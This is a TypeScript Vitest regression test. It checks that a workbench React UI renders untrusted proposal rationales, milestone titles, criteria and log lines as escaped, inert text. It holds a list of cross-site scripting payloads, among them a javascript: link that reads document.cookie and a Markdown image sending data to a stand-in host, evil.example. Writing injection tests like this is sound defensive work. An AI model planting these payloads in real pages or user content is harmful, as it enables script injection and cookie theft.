/**
 * Plan 10.5 — rendered-injection regression: REAL attack strings through the
 * live workbench render path (service -> adapter -> React views).
 *
 * Log lines, Markdown-shaped text, proposal rationales, and criterion
 * statements are untrusted content. Every view below must render them as
 * inert escaped text: no executable markup may survive.
 */

import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { ArtifactStore, ProjectService } from "@engineering-runtime/runtime";
import { createElement } from "react";
import { renderToString } from "react-dom/server";
import { afterEach, describe, expect, it } from "vitest";
import { loadWorkbenchViews } from "../src/live-adapter.ts";
import { LiveEvidenceView, LiveOverviewView, LivePlanView } from "../src/live-views.tsx";

const ATTACKS = [
	"<script>alert(1)</script>",
	"<img src=x onerror=alert(1)>",
	"<svg onload=alert(1)>",
	"[exfil](javascript:alert(document.cookie))",
	"![steal](https://evil.example/collect?c=data)",
	'<iframe src="https://evil.example"></iframe>',
];

const tempDirs: string[] = [];

afterEach(() => {
	for (const dir of tempDirs.splice(0)) {
		rmSync(dir, { recursive: true, force: true });
	}
});

describe("workbench rendered injection (10.5)", () => {
	it("renders REAL attack strings from proposals, criteria, and logs as inert text", async () => {
		const dir = mkdtempSync(join(tmpdir(), "workbench-injection-"));
		tempDirs.push(dir);
		const dbPath = join(dir, "runtime.sqlite");
		const artifactDir = join(dir, "artifacts");
		const artifacts = new ArtifactStore(artifactDir);
		const hostileLog = artifacts.putText(`${ATTACKS.join("\n")}\n`, "text/plain; charset=utf-8");
		const projectId = "wb-injection";
		const service = await ProjectService.open(dbPath);
		try {
			await service.createProject({
				commandId: "cmd-injection-create",
				expectedRevision: null,
				actor: "workbench-test",
				input: { id: projectId, objective: "Injection probe <script>alert(1)</script>" },
			});
			await service.proposeRevision({
				commandId: "cmd-injection-propose",
				expectedRevision: 1,
				actor: "workbench-test",
				projectId,
				input: {
					id: "prop-injection",
					basedOnRevision: 1,
					basedOnAcceptedPlanRevision: 0,
					rationale: `Hostile rationale: ${ATTACKS[0]} ${ATTACKS[3]}`,
					proposedDelta: {
						milestones: [
							{
								id: "m-injection",
								title: `Milestone ${ATTACKS[1]}`,
								acceptedScopeRevision: 0,
								lifecycle: "draft",
								dependencies: [],
								criteria: [
									{
										id: "c-injection",
										version: 1,
										statement: `Statement ${ATTACKS[0]}`,
										evidenceClass: "functional-check",
										requiredAt: "completion",
									},
								],
							},
						],
					},
				},
			});
			await service.acceptRevision({
				commandId: "cmd-injection-accept",
				expectedRevision: 2,
				actor: "workbench-test",
				projectId,
				proposalId: "prop-injection",
			});
			await service.recordVerificationRun({
				runId: "vr-injection-1",
				request: {
					projectId,
					milestoneId: "m-injection",
					taskId: "t-injection",
					attempt: 1,
					acceptedPlanRevision: 1,
					criterionId: "c-injection",
					criterionVersion: 1,
					candidateTreeDigest: "sha256:injection-candidate",
					verifierDigest: "sha256:injection-verifier",
					command: "run-checks",
					args: [],
					workingDirectory: "/workspace",
					environmentDescriptor: {},
					timeoutMs: 1000,
					authority: "supervised-test",
				},
				status: "failed",
				exitCode: 1,
				signal: null,
				stdoutArtifactHash: hostileLog.sha256,
				stderrArtifactHash: null,
				candidateDigestBefore: "sha256:injection-candidate",
				candidateDigestAfter: "sha256:injection-candidate",
				startedAt: new Date().toISOString(),
				completedAt: new Date().toISOString(),
				producerIdentity: "supervised-test",
			});
			const views = await loadWorkbenchViews(service, projectId, { artifactStore: artifacts });

			const html = [
				renderToString(
					createElement(LiveOverviewView, {
						view: views.overview,
						brief: views.brief,
						decisions: views.decisions,
						budget: views.budget,
					}),
				),
				renderToString(
					createElement(LivePlanView, {
						view: views.plan,
						proposals: views.proposals,
						previews: views.previews,
						sources: views.sources,
					}),
				),
				renderToString(
					createElement(LiveEvidenceView, {
						view: views.evidence,
						verificationRuns: views.verificationRuns,
						assessments: views.assessments,
						logExcerpts: views.logExcerpts,
						observations: views.observations,
					}),
				),
			].join("\n");

			// No executable markup survives anywhere in the rendered views.
			expect(html).not.toContain("<script>");
			expect(html).not.toContain("<img ");
			expect(html).not.toContain("<svg");
			expect(html).not.toContain("<iframe");
			// The hostile content is still visible as escaped text for review.
			expect(html).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
			expect(html).toContain("&lt;img src=x onerror=alert(1)&gt;");
		} finally {
			service.close();
		}
	});
});
